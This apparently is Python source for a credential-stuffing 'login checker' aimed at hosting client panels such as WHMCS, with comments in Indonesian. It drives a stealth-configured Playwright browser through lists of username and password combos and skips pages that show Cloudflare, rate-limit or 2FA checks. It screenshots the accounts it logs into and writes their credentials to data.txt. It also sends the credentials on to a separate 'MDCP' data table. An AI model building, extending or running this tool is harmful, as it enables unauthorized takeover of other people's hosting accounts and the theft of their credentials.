"""Login checker utama untuk hosting panel."""

import asyncio
import os
import re

from colorama import Fore, Style
from playwright.async_api import TimeoutError as PlaywrightTimeoutError

from app.browser import apply_stealth, block_resources
from app.config import (
    CHECKED_ACCOUNTS_FILE,
    SCREENSHOT_ENABLED,
    SSIAPA_DIR_PREFIX,
    SUCCESS_DIR_PREFIX,
    TIMEOUT_MS,
    VIEWPORT,
)
from app.dashboard import detect_dashboard_stats, has_generic_dashboard_stats
from app.mdcp_runner import send_to_table
from app.selectors import (
    CLOUDFLARE_BODY_MARKERS,
    CLOUDFLARE_SELECTORS,
    CLOUDFLARE_TITLE_MARKERS,
    ERROR_ALERTS,
    PASS_SELECTORS,
    RATE_LIMIT_BODY_MARKERS,
    RATE_LIMIT_TITLE_MARKERS,
    SUBMIT_SELECTORS,
    TWO_FA_BODY_MARKERS,
    TWO_FA_SELECTORS,
    TWO_FA_URL_FRAGMENTS,
    USER_SELECTORS,
)
from app.state import (
    check_counter,
    counter_lock,
    screenshot_counter,
    total_tasks,
)


async def _is_two_factor_page(page) -> bool:
    """Deteksi halaman 2FA WHMCS (password OK, butuh kode TOTP)."""
    for sel in TWO_FA_SELECTORS:
        loc = page.locator(sel)
        if await loc.count() > 0 and await loc.first.is_visible():
            return True

    url = page.url.lower()
    if any(fragment in url for fragment in TWO_FA_URL_FRAGMENTS):
        key_input = page.locator("input[name='key'], input[name='twofabackupcode']")
        if await key_input.count() > 0 and await key_input.first.is_visible():
            return True

    try:
        body = (await page.locator("body").inner_text()).lower()
        if any(marker in body for marker in TWO_FA_BODY_MARKERS):
            if await page.locator("#frmTwoFactorChallenge, #frmTwoFactorBackup").count() > 0:
                return True
            if "input[name='key']" in (await page.content()).lower():
                return True
    except Exception:
        pass
    return False


async def _is_cloudflare_page(page) -> bool:
    """Deteksi halaman challenge Cloudflare."""
    for sel in CLOUDFLARE_SELECTORS:
        loc = page.locator(sel)
        if await loc.count() == 0:
            continue
        if "iframe" in sel:
            return True
        if await loc.first.is_visible():
            return True

    try:
        title = (await page.title()).lower()
        if any(m in title for m in CLOUDFLARE_TITLE_MARKERS):
            return True
        body = (await page.locator("body").inner_text()).lower()
        if any(m in body for m in CLOUDFLARE_BODY_MARKERS):
            return True
        if "cloudflare" in body and (
            "verifying" in body or "security" in body or "bot" in body
        ):
            return True
    except Exception:
        pass
    return False


async def _is_rate_limited_page(page) -> bool:
    """Deteksi HTTP 429 / rate limit."""
    try:
        title = (await page.title()).lower()
        if any(m in title for m in RATE_LIMIT_TITLE_MARKERS):
            return True
        body = (await page.locator("body").inner_text()).lower()
        if any(m in body for m in RATE_LIMIT_BODY_MARKERS):
            return True
        stripped = re.sub(r"\s+", " ", body).strip()
        if stripped in ("429", "too many requests", "error 429"):
            return True
    except Exception:
        pass
    return False


async def _get_block_reason(page) -> str | None:
    """Return '429', 'cf', '2fa' jika halaman harus di-skip (tidak disimpan)."""
    if await _is_rate_limited_page(page):
        return "429"
    if await _is_cloudflare_page(page):
        return "cf"
    if await _is_two_factor_page(page):
        return "2fa"
    return None


def _block_message(reason: str, tag: str, domain: str, username: str) -> None:
    labels = {
        "429": "429    ",
        "cf": "CF     ",
        "2fa": "2FA    ",
    }
    notes = {
        "429": "rate limit / too many requests (skip)",
        "cf": "Cloudflare challenge (skip)",
        "2fa": "password OK, perlu kode 2FA (skip)",
    }
    print(
        Fore.YELLOW
        + f"{tag} {labels.get(reason, 'SKIP  ')} -> {domain} | {username} | {notes.get(reason, 'skip')}"
    )


async def process_target(browser, domain, url, username, password, sem, checked_accounts):
    combo_key = f"{url}|{username}|{password}"
    async with sem:
        global check_counter
        async with counter_lock:
            check_counter += 1
            current_check = check_counter

        tag = f"[{current_check}/{total_tasks}]"

        context = await browser.new_context(
            ignore_https_errors=True,
            viewport=VIEWPORT,
        )
        await apply_stealth(context)
        page = await context.new_page()
        await page.route("**/*", block_resources)

        try:
            print(Fore.YELLOW + f"{tag} CEK    -> {domain} | {username}")

            response = await page.goto(url, timeout=TIMEOUT_MS, wait_until="domcontentloaded")
            if response and response.status == 429:
                _block_message("429", tag, domain, username)
                return

            block = await _get_block_reason(page)
            if block:
                _block_message(block, tag, domain, username)
                return

            user_input = None
            for sel in USER_SELECTORS:
                if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                    user_input = page.locator(sel).first
                    break

            pass_input = None
            for sel in PASS_SELECTORS:
                if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                    pass_input = page.locator(sel).first
                    break

            if not user_input or not pass_input:
                block = await _get_block_reason(page)
                if block:
                    _block_message(block, tag, domain, username)
                else:
                    print(Fore.RED + f"{tag} SKIP   -> {domain} | Form login tidak ditemukan")
                return

            await user_input.fill(username, timeout=TIMEOUT_MS)
            await pass_input.fill(password, timeout=TIMEOUT_MS)

            submit_btn = None
            try:
                login_form = page.locator("form").filter(has=page.locator("input[type='password']")).first
                if await login_form.count() > 0:
                    for sel in SUBMIT_SELECTORS:
                        candidate = login_form.locator(sel)
                        if await candidate.count() > 0 and await candidate.first.is_visible():
                            submit_btn = candidate.first
                            break
            except Exception:
                pass

            if not submit_btn:
                for sel in SUBMIT_SELECTORS:
                    if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                        submit_btn = page.locator(sel).first
                        break

            try:
                if submit_btn:
                    try:
                        async with page.expect_navigation(timeout=TIMEOUT_MS, wait_until="domcontentloaded"):
                            await submit_btn.click(timeout=TIMEOUT_MS)
                    except Exception:
                        await submit_btn.click(timeout=TIMEOUT_MS)
                else:
                    try:
                        async with page.expect_navigation(timeout=TIMEOUT_MS, wait_until="domcontentloaded"):
                            await pass_input.press("Enter", timeout=TIMEOUT_MS)
                    except Exception:
                        await pass_input.press("Enter", timeout=TIMEOUT_MS)
            except Exception:
                pass

            try:
                await page.wait_for_load_state("networkidle", timeout=8000)
            except Exception:
                try:
                    await page.wait_for_load_state("domcontentloaded", timeout=5000)
                except Exception:
                    pass

            try:
                await page.wait_for_timeout(1500)
            except Exception:
                pass

            dashboard = await detect_dashboard_stats(page)
            whmcs_panel_detected = dashboard.panel_detected
            services_count = dashboard.services
            domains_count = dashboard.domains

            if whmcs_panel_detected:
                has_stats = dashboard.has_stats
                s_disp = services_count if services_count is not None else "?"
                d_disp = domains_count if domains_count is not None else "?"
                print(Fore.CYAN + f"{tag} WHMCS  -> {domain} | S={s_disp} D={d_disp}")
            else:
                has_stats = await has_generic_dashboard_stats(page)

            form_disappeared = True
            for sel in PASS_SELECTORS:
                if await page.locator(sel).count() > 0 and await page.locator(sel).first.is_visible():
                    form_disappeared = False
                    break

            has_error = False
            for err in ERROR_ALERTS:
                if await page.locator(err).count() > 0 and await page.locator(err).first.is_visible():
                    has_error = True
                    break

            block = await _get_block_reason(page)

            should_save = False
            save_dir = None

            if block:
                _block_message(block, tag, domain, username)
            elif whmcs_panel_detected:
                if has_stats:
                    should_save = True
                    save_dir = os.path.join(SUCCESS_DIR_PREFIX, domain)
                    print(
                        Fore.GREEN
                        + Style.BRIGHT
                        + f"{tag} SUKSES -> {domain} | {username} | S={services_count} D={domains_count} -> SUCCESS/"
                    )
                elif form_disappeared and not has_error:
                    print(Fore.YELLOW + f"{tag} KOSONG -> {domain} | {username} | S=0 D=0")
                else:
                    print(Fore.RED + f"{tag} GAGAL  -> {domain} | {username}")
            else:
                if has_stats or (form_disappeared and not has_error):
                    should_save = True
                    if has_stats:
                        save_dir = os.path.join(SUCCESS_DIR_PREFIX, domain)
                        print(
                            Fore.GREEN
                            + Style.BRIGHT
                            + f"{tag} SUKSES -> {domain} | {username} -> SUCCESS/"
                        )
                    else:
                        save_dir = os.path.join(SSIAPA_DIR_PREFIX, domain)
                        print(
                            Fore.GREEN
                            + Style.BRIGHT
                            + f"{tag} SUKSES -> {domain} | {username} -> SSIAPA/"
                        )
                else:
                    print(Fore.RED + f"{tag} GAGAL  -> {domain} | {username}")

            if should_save and save_dir:
                os.makedirs(save_dir, exist_ok=True)

                global screenshot_counter
                async with counter_lock:
                    screenshot_counter += 1
                    current_num = screenshot_counter

                if SCREENSHOT_ENABLED:
                    try:
                        await page.wait_for_load_state("networkidle", timeout=3000)
                    except Exception:
                        pass

                    ss_path = os.path.join(save_dir, f"{current_num}.png")

                    try:
                        await page.screenshot(path=ss_path, type="png", full_page=True, timeout=TIMEOUT_MS)
                    except Exception:
                        print(Fore.YELLOW + f"{tag} WARN   -> Gagal screenshot: {domain}")

                data_path = os.path.join(save_dir, "data.txt")
                with open(data_path, "a", encoding="utf-8") as f:
                    f.write(f"{current_num}|{url}|{username}|{password}\n")
                    f.flush()
                    os.fsync(f.fileno())

                table_category = "success" if save_dir.startswith(SUCCESS_DIR_PREFIX) else "ssiapa"
                try:
                    # send_to_table pakai requests (sync/blocking) - lempar ke
                    # thread terpisah supaya tidak membekukan event loop
                    # asyncio (dan task lain yang sedang jalan paralel) kalau
                    # panel MDCP lambat merespon atau network hang.
                    await asyncio.to_thread(send_to_table, table_category, url, username, password, label=domain)
                except Exception as exc:
                    print(Fore.YELLOW + f"{tag} WARN   -> Gagal kirim Tabel Data Host: {exc}")

        except PlaywrightTimeoutError:
            print(Fore.RED + f"{tag} TIMEOUT-> {domain} | {username}")
        except Exception as e:
            print(Fore.RED + f"{tag} ERROR  -> {domain} | {str(e)[:80]}")
        finally:
            async with counter_lock:
                if combo_key not in checked_accounts:
                    checked_accounts.add(combo_key)
                    with open(CHECKED_ACCOUNTS_FILE, "a", encoding="utf-8") as cfile:
                        cfile.write(f"{combo_key}\n")
                        cfile.flush()
                        os.fsync(cfile.fileno())
            await page.close()
            await context.close()
